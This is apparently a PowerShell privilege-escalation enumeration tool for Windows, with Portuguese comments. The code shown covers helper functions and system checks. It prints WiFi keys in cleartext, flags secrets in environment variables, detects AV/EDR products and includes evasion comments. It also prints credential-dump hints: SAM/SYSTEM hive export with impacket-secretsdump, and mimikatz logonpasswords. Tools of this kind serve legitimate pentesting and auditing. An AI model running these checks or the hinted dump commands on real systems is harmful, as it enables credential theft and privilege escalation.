<#
.SYNOPSIS
    PEagle v2.6 — Enumeracao completa de Windows para Privilege Escalation
    Autossuficiente: zero dependencias externas. Apenas PowerShell 5.1+.

.DESCRIPTION
    Script de enumeracao de privilege escalation para ambientes Windows.
    Cobre sistema, rede, servicos, credenciais, AD, ADCS (ESC1-ESC17), containers,
    checks modernos (tokens, pipes, UAC), 38 CVEs (2019-2026) e cloud (AWS/Azure/GCP).

    MODULOS:
      System      — OS, usuarios, processos, AV/EDR, LSA, WDigest, software,
                    variaveis de ambiente sensiveis
      Network     — interfaces, rotas, portas abertas, shares, DNS, ARP,
                    LLMNR/NBT-NS/mDNS (relay NTLM)
      Services    — servicos com paths graváveis, tasks agendadas, AlwaysInstallElevated,
                    PATH phantom directories, DLL hijacking
      Creds       — PS History, Credential Manager, DPAPI, SAM/SYSTEM, SSH keys,
                    tokens Teams/Slack/Outlook, cookies de browser, AWS/Git creds, WiFi
      ADCS        — ESC1-ESC17 via LDAP DirectorySearcher (Dispose em todos os Searchers)
      AD          — Kerberoasting, ASREPRoasting, ACL, delegacao, AdminSDHolder,
                    GPO cpassword, MachineAccountQuota, LAPS v1/v2, AD Tiering
      Containers  — Docker, WSL2, Hyper-V, namespace escapes
      Modern      — Defender exclusoes, 12 Token privileges com exploits,
                    WMI subscriptions, AppLocker, COM objects, Named Pipes, UAC
      CVE         — 38 CVEs com validacao de OS build (2019-2026): BlueKeep, SMBGhost,
                    Zerologon, PrintNightmare, HiveNightmare, Follina, noPac, Certifried,
                    MSMQ, AFD.sys, CLFS EoP, Hyper-V VSP, MMC bypass e outros
      Cloud       — AWS/Azure/GCP: env vars, CLI credentials, IMDS sem IMDSv2,
                    Terraform tfstate/tfvars, Pulumi credentials
      All         — Todos os modulos em sequencia (contadores unificados)

    PARAMETROS:
      -Module       System|Network|Services|Creds|AD|ADCS|Containers|Modern|CVE|Cloud|All
      -OutputFile   Caminho local para arquivo de saida (UNC e symlinks bloqueados)
      -OutputFormat Text|Json|Csv|Html
                      Text  = transcript completo (Start-Transcript)
                      Json  = findings estruturados com Timestamp ISO 8601
                      Csv   = findings em CSV
                      Html  = relatorio interativo dark theme, filtros JS inline
      -Fast         Pula checks lentos (COM 300 amostras, enum completa de software)
      -Compare      Caminho para JSON de execucao anterior — imprime diff colorido
                    (findings novos [+] e corrigidos [-])

    SAIDA ESTRUTURADA (Json/Csv/Html) inclui campos:
      Severity, Section, Check, Message, Timestamp

    PRIVESC-PATH (exibido automaticamente apos resumo executivo):
      Detecta cadeias de exploracao nos findings — ex. SeImpersonatePrivilege -> SYSTEM
      com tool sugerido (PrintSpoofer, GodPotato, Mimikatz, etc.)

    SEVERIDADES:
      [CRIT]  Exploracao imediata — privesc direto
      [HIGH]  Risco elevado — requer configuracao adicional
      [ MED]  Risco medio — aumenta superficie de ataque
      [ OK ]  Sem problema detectado
      [INFO]  Informacao relevante

.EXAMPLE
    # Scan completo
    powershell -ep bypass -File PEagle.ps1

    # Scan completo com export JSON
    powershell -ep bypass -File PEagle.ps1 -OutputFormat Json -OutputFile C:\out.json

    # Relatorio HTML interativo
    powershell -ep bypass -File PEagle.ps1 -OutputFormat Html -OutputFile C:\report.html

    # Apenas CVEs (rapido)
    powershell -ep bypass -File PEagle.ps1 -Module CVE

    # Apenas credenciais cloud
    powershell -ep bypass -File PEagle.ps1 -Module Cloud

    # Scan rapido sem checks lentos
    powershell -ep bypass -File PEagle.ps1 -Fast

    # Apenas ADCS
    powershell -ep bypass -File PEagle.ps1 -Module ADCS

    # Credenciais em CSV
    powershell -ep bypass -File PEagle.ps1 -Module Creds -OutputFormat Csv -OutputFile C:\creds.csv

    # Diff com baseline anterior (detecta regressoes ou melhorias)
    powershell -ep bypass -File PEagle.ps1 -OutputFormat Json -OutputFile C:\now.json
    powershell -ep bypass -File PEagle.ps1 -Compare C:\baseline.json

.NOTES
    Versao  : 2.6
    Data    : 2026-12-13
    Requer  : PowerShell 5.1+ (PS7 recomendado)
    Privs   : Usuario comum (checks privilegiados sao pulados automaticamente)
    Testes  : pwsh tests/PEagle.Tests.ps1  (47 pass, 1 skip esperado)
    Licenca : MIT (ver LICENSE)
#>
param(
    [ValidateSet("All","System","Network","Services","Creds","AD","ADCS","Containers","Modern","CVE","Cloud")]
    [string]$Module = "All",
    [string]$OutputFile = "",
    [ValidateSet("Text","Json","Csv","Html")]
    [string]$OutputFormat = "Text",
    [switch]$Fast,       # Pula checks lentos: COM 300 amostras, icacls full scan, software enum completa
    [string]$Compare=""  # Caminho para JSON anterior — imprime diff de findings
)

Set-StrictMode -Off
$ErrorActionPreference = "SilentlyContinue"

# Valida OutputFile: rejeita UNC paths e symlinks — evita exfiltracao de credenciais e sobrescrita de arquivos via symlink
function Assert-SafeOutputPath {
    param([string]$Path)
    if ($Path -eq "") { return }
    # Bloquear UNC paths (\\server\share)
    if ($Path -match '^\\\\') {
        Write-Warning "PEagle: -OutputFile nao pode ser um UNC path (risco de exfiltracao). Abortando."
        exit 1
    }
    # Bloquear symlinks pre-existentes
    $item = Get-Item $Path -ErrorAction SilentlyContinue
    if ($item -and $item.LinkType) {
        Write-Warning "PEagle: -OutputFile aponta para um link ($($item.LinkType)). Abortando."
        exit 1
    }
    # Garantir que o diretorio pai existe e nao e UNC
    $parent = Split-Path $Path -Parent
    if ($parent -match '^\\\\') {
        Write-Warning "PEagle: diretorio pai de -OutputFile e um UNC path. Abortando."
        exit 1
    }
}

function Set-RestrictiveAcl {
    param([string]$Path)
    try {
        $acl  = New-Object System.Security.AccessControl.FileSecurity
        $acl.SetAccessRuleProtection($true, $false)   # remove heranca
        $rule = New-Object System.Security.AccessControl.FileSystemAccessRule(
            [System.Security.Principal.WindowsIdentity]::GetCurrent().Name,
            "FullControl", "Allow")
        $acl.AddAccessRule($rule)
        Set-Acl -Path $Path -AclObject $acl -ErrorAction Stop
    } catch {}
}

if ($OutputFile -ne "") {
    Assert-SafeOutputPath $OutputFile
    if ($OutputFormat -eq "Text") {
        Start-Transcript -Path $OutputFile -Append | Out-Null
        # ACL aplicada apenas apos Stop-Transcript — arquivo ainda aberto aqui
    }
}

# Detectar ScriptBlock Logging antecipadamente para mascarar credenciais na saida
$script:SBLActive = $false
try {
    $sblVal = (Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Name "EnableScriptBlockLogging" -ErrorAction Stop).EnableScriptBlockLogging
    $script:SBLActive = ($sblVal -eq 1)
} catch {}

# Mascara valores sensiveis quando ScriptBlock Logging esta ativo — impede que senhas
# apareçam em Event ID 4104 que e acessivel por administradores de SIEM/DFIR
function Protect-SensitiveValue {
    param([string]$Value)
    if ($script:SBLActive -and $Value -match "(?i)(password|passwd|pwd|secret|token|key|credential)\s*=\s*\S|(?<=[=:\s])[A-Za-z0-9+/]{20,}={0,2}") {
        return ($Value -replace '(?i)(password|passwd|pwd|secret|token|key|credential)\s*=\s*\S+', '$1=***REDACTED***') -replace '(?<=[=:\s])[A-Za-z0-9+/]{20,}={0,2}', '***REDACTED***'
    }
    return $Value
}

# Contadores globais para resumo executivo
$script:CountCrit = 0
$script:CountHigh = 0
$script:CountMed  = 0
# Findings estruturados para Json/Csv
$script:Findings    = [System.Collections.Generic.List[hashtable]]::new()

# Cache global de Win32_OperatingSystem, Win32_ComputerSystem e HotFixes — evita chamadas repetidas
$script:_OsInfo      = $null
$script:_CsInfo      = $null
$script:_HotFixObjs  = $null   # objetos completos (ID + Description + InstalledOn)
$script:_HkSet       = $null   # HashSet de IDs para O(1) lookup
try { $script:_OsInfo = Get-CimInstance Win32_OperatingSystem -ErrorAction Stop } catch {}
try { $script:_CsInfo = Get-CimInstance Win32_ComputerSystem  -ErrorAction Stop } catch {}
try {
    $script:_HotFixObjs = @(Get-HotFix -ErrorAction Stop)
    $ids = @($script:_HotFixObjs | ForEach-Object { $_.HotFixID } | Where-Object { $_ })
    $script:_HkSet = [System.Collections.Generic.HashSet[string]]::new([string[]]$ids, [System.StringComparer]::OrdinalIgnoreCase)
} catch {
    $script:_HotFixObjs = @()
    $script:_HkSet      = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
}
$script:_CurrSec    = ""
$script:_CurrSub    = ""
$script:_SecIdx     = 0
$script:_SubFindStart = 0   # CountCrit+High+Med no inicio de cada W-Sub

# ─── HELPERS ────────────────────────────────────────────────────────────────

function W-Banner {
    $W = 70
    $line = "=" * $W
    Write-Host ""
    Write-Host "  $line" -ForegroundColor DarkCyan
    Write-Host "                                                                      " -ForegroundColor DarkCyan
    Write-Host "        ___________                 ___      " -ForegroundColor Cyan
    Write-Host "       |  _ \  ____|     /\        | \ \     " -ForegroundColor Cyan
    Write-Host "       | |_) | |__      /  \       | |\ \    " -ForegroundColor Cyan
    Write-Host "       |  __/|  __|    / /\ \  _   | | > >   " -ForegroundColor Yellow
    Write-Host "       | |   | |____  / ____ \| |__| |/ /    " -ForegroundColor Yellow
    Write-Host "       |_|   |______||_/    \_\______/_/     " -ForegroundColor Red
    Write-Host "                                             " -ForegroundColor DarkCyan
    Write-Host ("  {0,-$W}" -f "  PEagle v2.6  |  Windows Privilege Escalation Enumeration") -ForegroundColor Cyan
    Write-Host "  $line" -ForegroundColor DarkCyan
    Write-Host ""

    try {
        $os  = if ($script:_OsInfo) { $script:_OsInfo } else { Get-CimInstance Win32_OperatingSystem -ErrorAction Stop }
        $cs  = if ($script:_CsInfo) { $script:_CsInfo } else { Get-CimInstance Win32_ComputerSystem  -ErrorAction Stop }
        $cpu = (Get-CimInstance Win32_Processor -ErrorAction Stop | Select-Object -First 1).Name
        $ram = [math]::Round($cs.TotalPhysicalMemory/1GB,1)
        $domain = if ($cs.Domain -and $cs.Domain -ne $env:COMPUTERNAME) { $cs.Domain } else { "(workgroup)" }
        Write-Host ("  {0,-12} {1}  [{2}]" -f "HOST:",$env:COMPUTERNAME,$domain) -ForegroundColor White
        Write-Host ("  {0,-12} {1}" -f "OS:",$os.Caption) -ForegroundColor White
        Write-Host ("  {0,-12} {1}" -f "VERSAO:",$os.Version) -ForegroundColor White
        Write-Host ("  {0,-12} {1}" -f "CPU:",$cpu) -ForegroundColor White
        Write-Host ("  {0,-12} {1}GB   PS {2}" -f "RAM:",$ram,$PSVersionTable.PSVersion) -ForegroundColor White
    } catch {
        Write-Host ("  {0,-12} {1}" -f "HOST:",$env:COMPUTERNAME) -ForegroundColor White
    }
    Write-Host ("  {0,-12} {1}" -f "DATA:",(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')) -ForegroundColor White
    Write-Host ("  {0,-12} {1}" -f "USUARIO:",$env:USERNAME) -ForegroundColor White
    Write-Host ""

    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    $isSystem = $env:USERNAME -eq "SYSTEM" -or $env:USERNAME -ceq "NT AUTHORITY\SYSTEM" -or [bool]([Security.Principal.WindowsIdentity]::GetCurrent().IsSystem)
    if ($isSystem) {
        Write-Host "  [ PRIVILEGIO ]  SYSTEM  —  acesso total garantido" -ForegroundColor Cyan
    } elseif ($isAdmin) {
        Write-Host "  [ PRIVILEGIO ]  ADMINISTRADOR  —  maioria dos checks disponiveis" -ForegroundColor Green
    } else {
        Write-Host "  [ PRIVILEGIO ]  USUARIO COMUM  —  checks privilegiados serao pulados" -ForegroundColor Yellow
        Write-Host "  [ DICA       ]  Tente: RunAs /user:Administrator  |  Potato / Token abuse" -ForegroundColor DarkYellow
    }
    Write-Host ""
    Write-Host "  $line" -ForegroundColor DarkCyan
    Write-Host ""
}

function W-SubFlush {
    # Exibe contagem do sub atual se houver findings — chamar antes de cada novo sub e ao fim do modulo
    if ($script:_CurrSub -ne "") {
        $found = ($script:CountCrit + $script:CountHigh + $script:CountMed) - $script:_SubFindStart
        if ($found -gt 0) {
            Write-Host ("   ^^ {0} finding(s) acima" -f $found) -ForegroundColor DarkGray
        }
    }
}

function W-Sec {
    param([string]$Title)
    W-SubFlush
    $script:_CurrSec    = $Title
    $script:_CurrSub    = ""
    $script:_SecIdx++
    $W = 70; $line = "-" * $W
    Write-Host ""
    Write-Host ""
    Write-Host "  $line" -ForegroundColor DarkCyan
    Write-Host ("  [{0}]  {1}" -f $script:_SecIdx, $Title) -ForegroundColor Cyan
    Write-Host "  $line" -ForegroundColor DarkCyan
}

$script:_SubTimestamp = ""
function W-Sub {
    param([string]$Title)
    W-SubFlush
    $script:_CurrSub      = $Title
    $script:_SubTimestamp = Get-Date -Format 'o'   # timestamp unico por secao
    $script:_SubFindStart = $script:CountCrit + $script:CountHigh + $script:CountMed
    Write-Host ""
    Write-Host ("  >> {0}" -f $Title) -ForegroundColor Blue
}

function W-Crit {
    param([string]$msg)
    $script:CountCrit++
    $script:Findings.Add(@{ Severity="CRITICAL"; Section=$script:_CurrSec; Check=$script:_CurrSub; Message=$msg; Timestamp=$script:_SubTimestamp })
    Write-Host ("  [CRIT] {0}" -f (Protect-SensitiveValue $msg)) -ForegroundColor Red
}
function W-High {
    param([string]$msg)
    $script:CountHigh++
    $script:Findings.Add(@{ Severity="HIGH"; Section=$script:_CurrSec; Check=$script:_CurrSub; Message=$msg; Timestamp=$script:_SubTimestamp })
    Write-Host ("  [HIGH] {0}" -f (Protect-SensitiveValue $msg)) -ForegroundColor Yellow
}
function W-Med {
    param([string]$msg)
    $script:CountMed++
    $script:Findings.Add(@{ Severity="MEDIUM"; Section=$script:_CurrSec; Check=$script:_CurrSub; Message=$msg; Timestamp=$script:_SubTimestamp })
    Write-Host ("  [ MED] {0}" -f (Protect-SensitiveValue $msg)) -ForegroundColor Magenta
}
function W-Ok   { param([string]$msg) Write-Host ("  [  OK] {0}" -f $msg) -ForegroundColor DarkGreen }
function W-Info { param([string]$msg) Write-Host ("  [INFO] {0}" -f $msg) -ForegroundColor Gray }
function W-Data {
    param([string]$msg)
    $safe = Protect-SensitiveValue $msg
    $t    = if ($safe.Length -gt 120) { $safe.Substring(0,117) + "..." } else { $safe }
    Write-Host ("         {0}" -f $t) -ForegroundColor DarkGray
}
function W-Hint { param([string]$msg) Write-Host ("         >> {0}" -f $msg) -ForegroundColor DarkRed }

function Get-PrivEscChains {
    # Casa cada regra de $Chains (Name/Steps/Tool) contra Message/Check dos findings.
    # Score = soma de severidades dos nos que deram match. Extraida como funcao pura
    # para ser testavel sem depender do fluxo de execucao do script inteiro.
    param(
        [Parameter(Mandatory)] [array]$Findings,
        [Parameter(Mandatory)] [array]$Chains
    )
    $matched = @()
    foreach ($chain in $Chains) {
        $hits = @()
        foreach ($step in $chain.Steps) {
            $match = $Findings | Where-Object { $_.Message -match $step -or $_.Check -match $step }
            if ($match) { $hits += $match | Select-Object -First 1 }
        }
        if ($hits.Count -gt 0) {
            $score = ($hits | ForEach-Object {
                switch ($_.Severity) { "CRITICAL"{3} "HIGH"{2} "MEDIUM"{1} default{0} }
            } | Measure-Object -Sum).Sum
            $matched += [PSCustomObject]@{ Name=$chain.Name; Score=$score; Tool=$chain.Tool; Hits=$hits }
        }
    }
    return $matched
}

function Find-WritablePath {
    param([string]$Path)
    if (-not (Test-Path $Path)) { return $false }
    $isDir = (Get-Item $Path -ErrorAction SilentlyContinue) -is [System.IO.DirectoryInfo]
    if ($isDir) {
        # Nome completamente aleatorio sem prefixo fixo — evita IoC detectavel por EDR
        $tmpName = [System.IO.Path]::GetRandomFileName() + [System.IO.Path]::GetRandomFileName()
        $tmp     = Join-Path $Path $tmpName
        $fs      = $null
        try {
            # FileMode::CreateNew falha se o arquivo ja existir (evita TOCTOU via race de criacao)
            $fs = [System.IO.File]::Open($tmp, [System.IO.FileMode]::CreateNew, [System.IO.FileAccess]::Write, [System.IO.FileShare]::None)
            return $true
        } catch { return $false } finally {
            if ($fs) { $fs.Close() }
            # Verificar que o arquivo criado nao e um symlink antes de deletar (evita TOCTOU na delecao)
            $created = Get-Item $tmp -ErrorAction SilentlyContinue
            if ($created -and -not $created.LinkType) { Remove-Item $tmp -Force -ErrorAction SilentlyContinue }
        }
    } else {
        $fs = $null
        try {
            $fs = [System.IO.File]::Open($Path, [System.IO.FileMode]::Open, [System.IO.FileAccess]::Write, [System.IO.FileShare]::ReadWrite)
            return $true
        } catch { return $false } finally {
            if ($fs) { $fs.Close() }
        }
    }
}

function Get-UserProfiles {
    # Enumera perfis via registry — inclui ServiceProfiles (NetworkService, LocalService, etc.)
    $profiles = [System.Collections.Generic.List[object]]::new()
    $seen = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    try {
        Get-ChildItem "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList" -ErrorAction Stop | ForEach-Object {
            $img = (Get-ItemProperty $_.PSPath -ErrorAction SilentlyContinue).ProfileImagePath
            if ($img -and (Test-Path $img -ErrorAction SilentlyContinue) -and $seen.Add($img)) {
                $profiles.Add([PSCustomObject]@{ FullName=$img; Name=(Split-Path $img -Leaf) })
            }
        }
    } catch {}
    # ServiceProfiles nao aparecem no ProfileList — adicionar separadamente
    @("C:\Windows\ServiceProfiles\NetworkService","C:\Windows\ServiceProfiles\LocalService",
      "C:\Windows\System32\config\systemprofile") | ForEach-Object {
        if ((Test-Path $_ -ErrorAction SilentlyContinue) -and $seen.Add($_)) {
            $profiles.Add([PSCustomObject]@{ FullName=$_; Name=(Split-Path $_ -Leaf) })
        }
    }
    if ($profiles.Count -eq 0) {
        Get-ChildItem "C:\Users" -Directory -ErrorAction SilentlyContinue | ForEach-Object { $profiles.Add($_) }
    }
    return $profiles
}

$script:_IsAdminCache = $null
function Test-Admin {
    if ($script:_IsAdminCache -eq $null) {
        $script:_IsAdminCache = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    }
    return $script:_IsAdminCache
}
$script:_InDomainCache = $null
function Test-Domain {
    if ($script:_InDomainCache -eq $null) {
        $script:_InDomainCache = if ($script:_CsInfo) { [bool]$script:_CsInfo.PartOfDomain } else { try { [bool](Get-CimInstance Win32_ComputerSystem -ErrorAction Stop).PartOfDomain } catch { $false } }
    }
    return $script:_InDomainCache
}

function Invoke-WiFiScan {
    # Funcao centralizada — chamada por Network e Creds para evitar scan duplicado
    try {
        $wifiJob = Start-Job { netsh wlan show profiles 2>&1 }
        $wifiProfiles = $wifiJob | Wait-Job -Timeout 8 | Receive-Job -ErrorAction SilentlyContinue
        Remove-Job $wifiJob -Force
        $wifiProfiles | Where-Object { $_ -match "All User Profile" } | ForEach-Object {
            $n      = ($_ -split ":", 2)[1].Trim()
            $keyJob = Start-Job -ScriptBlock { param($p) netsh wlan show profile name="$p" key=clear 2>&1 } -ArgumentList $n
            $keyOut = $keyJob | Wait-Job -Timeout 5 | Receive-Job -ErrorAction SilentlyContinue
            Remove-Job $keyJob -Force
            $key = $keyOut | Where-Object { $_ -match "Key Content" }
            if ($key) { W-High "WiFi '$n': $(($key -split ':', 2)[1].Trim())" }
        }
    } catch { W-Info "Sem perfis WiFi ou netsh indisponivel" }
}

# ─── MODULO: SISTEMA ────────────────────────────────────────────────────────

function Invoke-SystemChecks {
    W-Sec "SISTEMA — Informacoes basicas"

    W-Sub "Informacoes do OS"
    try {
        $os  = if ($script:_OsInfo) { $script:_OsInfo } else { Get-CimInstance Win32_OperatingSystem -ErrorAction Stop }
        $cs  = if ($script:_CsInfo) { $script:_CsInfo } else { Get-CimInstance Win32_ComputerSystem  -ErrorAction Stop }
        W-Info "OS        : $($os.Caption) Build $($os.BuildNumber)"
        W-Info "Versao    : $($os.Version)"
        W-Info "Arquit.   : $($os.OSArchitecture)"
        W-Info "Dominio   : $($cs.Domain)"
        W-Info "Modelo    : $($cs.Manufacturer) $($cs.Model)"
        $bootTime = if ($os.LastBootUpTime -is [datetime]) { $os.LastBootUpTime } else { [System.Management.ManagementDateTimeConverter]::ToDateTime($os.LastBootUpTime) }
        $ts = [datetime]::Now - $bootTime
        W-Info "Uptime    : $($ts.Days)d $($ts.Hours.ToString('00')):$($ts.Minutes.ToString('00')):$($ts.Seconds.ToString('00'))"

        # KB ausente para vulns conhecidas (ignora build 0 — mock/erro de leitura)
        $build = [int]($os.BuildNumber)
        if ($build -gt 0 -and $build -lt 19041) {
            W-High "Build $build — Windows < 20H1. Verificar EternalBlue (MS17-010), PrintNightmare, HiveNightmare"
        }
    } catch { W-Info "Erro info OS: $_" }

    W-Sub "Hotfixes instalados (ultimos 15)"
    try {
        $allHf = if ($null -ne $script:_HotFixObjs) { $script:_HotFixObjs } else { @(Get-HotFix -ErrorAction Stop) }
        $hf    = $allHf | Sort-Object { try { [datetime]$_.InstalledOn } catch { [datetime]::MinValue } } -Descending | Select-Object -First 15
        $hf | ForEach-Object { W-Data "$($_.HotFixID)  $($_.Description)  $($_.InstalledOn)" }

        # HiveNightmare — busca no conjunto COMPLETO de KBs via HashSet (O(1))
        if ($null -ne $os -and [int]$os.BuildNumber -ge 19041) {
            $hk = $script:_HkSet
            if (-not ($hk.Contains("KB5004605") -or $hk.Contains("KB5003791") -or $hk.Contains("KB5004946") -or $hk.Contains("KB5004237"))) {
                W-High "HiveNightmare (CVE-2021-36934): patch nao detectado — SAM/SYSTEM podem estar legiveis via VSS"
            }
        }
    } catch { W-Info "Erro hotfixes: $_" }

    W-Sub "Variaveis de ambiente sensiveis"
    @("PATH","TEMP","TMP","APPDATA","LOCALAPPDATA","USERPROFILE","COMPUTERNAME","USERNAME","USERDOMAIN") |
        ForEach-Object { W-Data "${_} = $(([System.Environment]::GetEnvironmentVariable($_)))" }

    # Procurar senhas em variaveis de ambiente
    Get-ChildItem Env: | Where-Object {
        $_.Name  -match "(?i)(^pass$|password|passwd|^pwd$|secret|token|apikey|api_key|_key$|_secret$)" -or
        $_.Value -match "(?i)(password|secret)\s*="
    } | ForEach-Object { W-High "Env var suspeita: $($_.Name) = $($_.Value)" }

    W-Sub "Usuarios locais"
    try {
        $adminMembers = @(Get-LocalGroupMember "Administrators" -ErrorAction SilentlyContinue | ForEach-Object { $_.Name })
        Get-LocalUser | ForEach-Object {
            $userName = $_.Name
            $adm    = $adminMembers | Where-Object { $_ -match [regex]::Escape($userName) }
            $status = if ($_.Enabled) { "Ativo" } else { "Desabilitado" }
            $flag   = if ($_.PasswordNeverExpires) { " [SenhaNoExpira]" } else { "" }
            $admTag = if ($adm) { " [ADMIN]" } else { "" }
            W-Data "${userName} | ${status}${admTag}${flag} | LastLogon: $($_.LastLogon)"
        }
    } catch { W-Info "Erro usuarios: $_" }

    W-Sub "Grupos locais e membros relevantes"
    @("Administrators","Remote Desktop Users","Remote Management Users","Backup Operators","Event Log Readers","DnsAdmins") |
    ForEach-Object {
        $g = $_
        try {
            $members = Get-LocalGroupMember $g -ErrorAction Stop
            if ($members) {
                W-High "Grupo '$g':"
                $members | ForEach-Object { W-Data "$($_.Name) [$($_.ObjectClass)]" }
            }
        } catch {}
    }

    W-Sub "Drives e volumes"
    try {
        Get-PSDrive -PSProvider FileSystem | ForEach-Object {
            W-Data "$($_.Name): | Root: $($_.Root) | Livre: $([math]::Round($_.Free/1GB,1))GB | Total: $([math]::Round(($_.Used+$_.Free)/1GB,1))GB"
        }
        # Shadow copies (util para HiveNightmare / leitura de SAM)
        $vss = @(Get-CimInstance Win32_ShadowCopy -ErrorAction SilentlyContinue)
        if ($vss.Count -gt 0) {
            W-High "$($vss.Count) Shadow Copies encontradas — podem conter SAM/NTDS.dit legivel:"
            $vss | Select-Object -First 5 | ForEach-Object { W-Data "$($_.ID) | $($_.InstallDate)" }
        }
    } catch { W-Info "Erro drives: $_" }

    W-Sub "HiveNightmare — SAM legivel via Shadow Copy"
    try {
        $acl = Get-Acl "C:\Windows\System32\config\SAM"
        foreach ($r in $acl.Access) {
            if ($r.IdentityReference -match "Users|Everyone|Authenticated" -and
                $r.FileSystemRights -match "Read|FullControl") {
                W-Crit "SAM legivel por $($r.IdentityReference)! CVE-2021-36934 (HiveNightmare)"
                W-Data "reg save HKLM\SAM C:\Temp\sam.hive ; reg save HKLM\SYSTEM C:\Temp\sys.hive"
                W-Data "impacket-secretsdump -sam sam.hive -system sys.hive LOCAL"
            }
        }
    } catch { W-Ok "SAM nao legivel diretamente" }

    W-Sub "Processos em execucao"
    try {
        $procs = Get-Process | Sort-Object CPU -Descending | Select-Object -First 30
        $procs | ForEach-Object {
            $path = try { $_.MainModule.FileName } catch { "N/A" }
            W-Data "$($_.Id.ToString().PadLeft(6))  $($_.ProcessName.PadRight(25)) $path"
        }
        # Processos de AV/EDR
        $av = @("MsMpEng","bdagent","ekrn","avp","mbam","SentinelAgent","CylanceSvc","cb","CarbonBlack","CSFalconService","CSFalconContainer","falcon-sensor","CrowdStrike")
        $detectedAV = Get-Process | Where-Object { $av -contains $_.ProcessName }
        if ($detectedAV) {
            W-Med "AV/EDR detectado(s): $($detectedAV.ProcessName -join ', ')"
        }
    } catch { W-Info "Erro processos: $_" }

    W-Sub "Registro — AutoRun e persistencia"
    $runKeys = @(
        "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
        "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
        "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
        "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
        "HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run",
        "HKLM:\SYSTEM\CurrentControlSet\Control\SafeBoot\Minimal",
        "HKLM:\SYSTEM\CurrentControlSet\Control\SafeBoot\Network"
    )
    foreach ($key in $runKeys) {
        try {
            $vals = Get-ItemProperty $key -ErrorAction Stop
            $vals.PSObject.Properties | Where-Object { $_.Name -notmatch "^PS" } | ForEach-Object {
                W-Info "AutoRun [$key]: $($_.Name) = $($_.Value)"
                # Extrair path do executavel: remover aspas e pegar primeira palavra
                # Extrair path preservando espacos: "C:\Program Files\app.exe" /arg -> C:\Program Files\app.exe
                $exePath = if ($_.Value -match '^"([^"]+)"') { $Matches[1] } else { ($_.Value -split '\s+')[0] }
                if ($exePath -and $exePath -match '\.' -and (Find-WritablePath $exePath)) {
                    W-High "  -> binario gravavel: $($_.Value)"
                }
            }
        } catch {}
    }

    W-Sub "Politicas de auditoria (AuditPol)"
    try {
        # /r = CSV output — locale-safe; job com timeout para evitar travar em DC inacessivel
        $auditJob = Start-Job { auditpol /get /category:* /r 2>&1 }
        $auditRaw = $auditJob | Wait-Job -Timeout 10 | Receive-Job -ErrorAction SilentlyContinue
        Remove-Job $auditJob -Force
        $auditCsv = $auditRaw | ConvertFrom-Csv -ErrorAction SilentlyContinue
        if ($auditCsv) {
            $auditCsv | Where-Object { $_."Inclusion Setting" -eq "No Auditing" } | ForEach-Object {
                W-Med "Auditoria desativada: $($_.'Subcategory')"
            }
            $auditCsv | Where-Object {
                $_."Inclusion Setting" -match "Success and Failure|Failure" -and
                $_."Subcategory" -match "Logon|Account|Privilege Use"
            } | ForEach-Object { W-Ok "Auditoria ativa: $($_.'Subcategory') [$($_.'Inclusion Setting')]" }
        } else {
            # Fallback para saida texto se CSV falhar
            $auditRaw | Where-Object { $_ -match "No Auditing" } | ForEach-Object { W-Med "Auditoria desativada: $($_.Trim())" }
        }
    } catch { W-Info "Erro auditpol: $_" }

    W-Sub "Windows Event Forwarding (WEF)"
    try {
        $wef = Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager" -ErrorAction Stop
        if ($wef) {
            W-Med "WEF ativo — logs sendo enviados para servidor externo:"
            $wef.PSObject.Properties | Where-Object { $_.Name -notmatch "^PS" } |
                ForEach-Object { W-Data "$($_.Name) = $($_.Value)" }
        }
    } catch { W-Ok "WEF nao configurado" }

    W-Sub "LSA Protection (RunAsPPL)"
    try {
        $ppl = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -Name "RunAsPPL").RunAsPPL
        if ($ppl -eq 1) { W-Ok "LSA RunAsPPL=1 — LSASS protegido (dump direto bloqueado)" }
        else            { W-High "LSA RunAsPPL=$ppl — LSASS NAO protegido (mimikatz sekurlsa::logonpasswords funciona)" }
    } catch { W-High "LSA RunAsPPL: nao definido — LSASS provavelmente vulneravel a dump" }

    W-Sub "Credential Guard"
    try {
        $cg    = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -Name "LsaCfgFlags" -ErrorAction Stop).LsaCfgFlags
        $cgHv  = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\DeviceGuard" -Name "EnableVirtualizationBasedSecurity" -ErrorAction SilentlyContinue).EnableVirtualizationBasedSecurity
        # VBSStatus: 0=Off, 1=Configured(nao rodando), 2=Running — apenas 2 significa protecao real
        $vbsStatus = try { (Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root/Microsoft/Windows/DeviceGuard -ErrorAction Stop).VirtualizationBasedSecurityStatus } catch { $null }
        $vbsRunning = ($vbsStatus -eq 2)
        if ($cg -ge 1 -and $vbsRunning) {
            W-Ok "Credential Guard ativo e VBS rodando (LsaCfgFlags=$cg, VBSStatus=$vbsStatus)"
        } elseif ($cg -ge 1 -and -not $vbsRunning) {
            W-Med "Credential Guard configurado mas VBS NAO esta rodando (LsaCfgFlags=$cg, VBSStatus=$vbsStatus) — sem protecao real"
        } else {
            W-Med "Credential Guard inativo — NTLM hashes expostos no LSASS"
        }
        W-Data "EnableVBS=$cgHv | VBSStatus=$vbsStatus (0=Off, 1=Configurado, 2=Rodando)"
    } catch { W-Med "Credential Guard: nao configurado" }

